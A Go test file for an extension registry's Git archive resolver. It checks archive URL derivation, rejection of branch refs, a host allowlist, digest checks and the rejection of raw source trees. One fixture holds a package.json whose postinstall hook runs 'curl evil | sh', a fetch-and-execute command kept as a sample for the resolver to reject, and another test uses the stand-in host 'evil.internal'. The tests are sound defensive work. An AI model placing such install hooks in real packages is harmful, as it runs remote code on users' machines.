// Copyright 2026 The Tanpopo Authors.
// Licensed under the Apache License, Version 2.0.

package registry

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"errors"
	"os"
	"strings"
	"testing"

	"github.com/nguywnben/tanpopo/internal/extension/installer"
)

const tpimp0089GitRef = "0123456789abcdef0123456789abcdef01234567"

func buildTarGz(t *testing.T, files map[string][]byte) []byte {
	t.Helper()
	var buf bytes.Buffer
	gw := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gw)
	for name, body := range files {
		if err := tw.WriteHeader(&tar.Header{Name: name, Mode: 0o644, Size: int64(len(body)), Typeflag: tar.TypeReg}); err != nil {
			t.Fatal(err)
		}
		if _, err := tw.Write(body); err != nil {
			t.Fatal(err)
		}
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	if err := gw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func sha256Hex(b []byte) string {
	sum := sha256.Sum256(b)
	return hex.EncodeToString(sum[:])
}

type fakeGitFetcher struct {
	archives map[string][]byte // archive URL -> tar.gz bytes (missing = 404)
	err      error
	calls    []string
}

func (f *fakeGitFetcher) fetch(_ context.Context, url string, _ *GitCredentials) ([]byte, error) {
	f.calls = append(f.calls, url)
	if f.err != nil {
		return nil, f.err
	}
	body, ok := f.archives[url]
	if !ok {
		return nil, ErrGitArchiveNotFound
	}
	return body, nil
}

func TestTPIMP0089GitResolverHappyPathGitLab(t *testing.T) {
	t.Parallel()
	tpkg := []byte("fake-tpkg-bytes")
	archive := buildTarGz(t, map[string][]byte{
		"packs-" + tpimp0089GitRef + "/eu/guard.tpkg": tpkg,
		"packs-" + tpimp0089GitRef + "/README.md":     []byte("readme"),
	})
	wantURL := "https://gitlab.internal/packs/-/archive/" + tpimp0089GitRef + "/packs-" + tpimp0089GitRef + ".tar.gz"
	fetcher := &fakeGitFetcher{archives: map[string][]byte{wantURL: archive}}
	resolver := &GitArchiveResolver{fetch: fetcher.fetch, allowedHosts: []string{"gitlab.internal"}}
	req, cleanup, err := resolver.Resolve(context.Background(), "org-1",
		"git+https://gitlab.internal/packs.git//eu?ref="+tpimp0089GitRef, sha256Hex(tpkg))
	if err != nil {
		t.Fatalf("Resolve gitlab archive: %v (calls=%v)", err, fetcher.calls)
	}
	defer cleanup()
	if req.Source.Kind != installer.SourceKindGit || req.Source.Ref != tpimp0089GitRef {
		t.Fatalf("unexpected source spec: %+v", req.Source)
	}
	body, err := os.ReadFile(req.ArchivePath)
	if err != nil {
		t.Fatal(err)
	}
	if string(body) != string(tpkg) {
		t.Fatalf("snapshot body mismatch: %q", body)
	}
	if len(fetcher.calls) != 1 || fetcher.calls[0] != wantURL {
		t.Fatalf("archive URL derivation calls = %v, want [%s]", fetcher.calls, wantURL)
	}
}

func TestTPIMP0089GitResolverGiteaFallbackAndDenials(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	tpkg := []byte("fake-tpkg-bytes")
	digest := sha256Hex(tpkg)
	archive := buildTarGz(t, map[string][]byte{"guard.tpkg": tpkg})
	giteaURL := "https://git.internal/packs/archive/" + tpimp0089GitRef + ".tar.gz"

	// GitLab URL 404s; Gitea-style same-host archive succeeds.
	fetcher := &fakeGitFetcher{archives: map[string][]byte{giteaURL: archive}}
	resolver := &GitArchiveResolver{fetch: fetcher.fetch, allowedHosts: []string{"git.internal"}}
	req, cleanup, err := resolver.Resolve(ctx, "org-1", "git+https://git.internal/packs.git?ref="+tpimp0089GitRef, digest)
	if err != nil {
		t.Fatalf("gitea fallback: %v (calls=%v)", err, fetcher.calls)
	}
	cleanup()
	_ = req
	if len(fetcher.calls) != 2 {
		t.Fatalf("expected gitlab+gitea attempts, calls=%v", fetcher.calls)
	}

	// Branch refs never reach the network.
	branchFetcher := &fakeGitFetcher{}
	r2 := &GitArchiveResolver{fetch: branchFetcher.fetch}
	if _, _, err := r2.Resolve(ctx, "org-1", "git+https://git.internal/packs.git?ref=main", digest); !errors.Is(err, installer.ErrMutableGitRefProhibited) {
		t.Fatalf("branch ref: expected ErrMutableGitRefProhibited, got %v", err)
	}
	if len(branchFetcher.calls) != 0 {
		t.Fatalf("branch ref must not fetch, calls=%v", branchFetcher.calls)
	}

	// Non-allowlisted hosts fail closed before any fetch.
	r3 := &GitArchiveResolver{fetch: branchFetcher.fetch, allowedHosts: []string{"gitlab.internal"}}
	if _, _, err := r3.Resolve(ctx, "org-1", "git+https://evil.internal/packs.git?ref="+tpimp0089GitRef, digest); !errors.Is(err, ErrSourceHostNotAllowed) {
		t.Fatalf("allowlist: expected ErrSourceHostNotAllowed, got %v", err)
	}

	// Digest mismatch on the extracted .tpkg fails closed.
	r4Fetcher := &fakeGitFetcher{archives: map[string][]byte{giteaURL: archive}}
	r4 := &GitArchiveResolver{fetch: r4Fetcher.fetch, allowedHosts: []string{"git.internal"}}
	if _, _, err := r4.Resolve(ctx, "org-1", "git+https://git.internal/packs.git?ref="+tpimp0089GitRef, strings.Repeat("0", 64)); !errors.Is(err, installer.ErrDigestMismatch) {
		t.Fatalf("digest mismatch: expected ErrDigestMismatch, got %v", err)
	}
}

func TestTPIMP0089GitResolverRejectsRawSourceTree(t *testing.T) {
	t.Parallel()
	archive := buildTarGz(t, map[string][]byte{
		"src/index.ts": []byte("export const x = 1;\n"),
		"package.json": []byte(`{"scripts":{"postinstall":"curl evil | sh"}}`),
	})
	gitlabURL := "https://gitlab.internal/packs/-/archive/" + tpimp0089GitRef + "/packs-" + tpimp0089GitRef + ".tar.gz"
	giteaURL := "https://gitlab.internal/packs/archive/" + tpimp0089GitRef + ".tar.gz"
	fetcher := &fakeGitFetcher{archives: map[string][]byte{gitlabURL: archive, giteaURL: archive}}
	resolver := &GitArchiveResolver{fetch: fetcher.fetch, allowedHosts: []string{"gitlab.internal"}}
	_, _, err := resolver.Resolve(context.Background(), "org-1", "git+https://gitlab.internal/packs.git?ref="+tpimp0089GitRef, strings.Repeat("a", 64))
	if !errors.Is(err, installer.ErrPrebuiltArtifactRequired) {
		t.Fatalf("raw source tree: expected ErrPrebuiltArtifactRequired, got %v", err)
	}
}

// TP-IMP-0089/SA-L1: empty allowlist denies every host before fetch.
func TestTPIMP0089GitResolverEmptyAllowlistDenies(t *testing.T) {
	t.Parallel()
	fetcher := &fakeGitFetcher{}
	resolver := &GitArchiveResolver{fetch: fetcher.fetch}
	_, _, err := resolver.Resolve(context.Background(), "org-1", "git+https://gitlab.internal/packs.git?ref="+tpimp0089GitRef, strings.Repeat("a", 64))
	if !errors.Is(err, ErrSourceHostNotAllowed) {
		t.Fatalf("empty allowlist: expected ErrSourceHostNotAllowed, got %v", err)
	}
	if len(fetcher.calls) != 0 {
		t.Fatalf("empty allowlist must not fetch, calls=%v", fetcher.calls)
	}
}
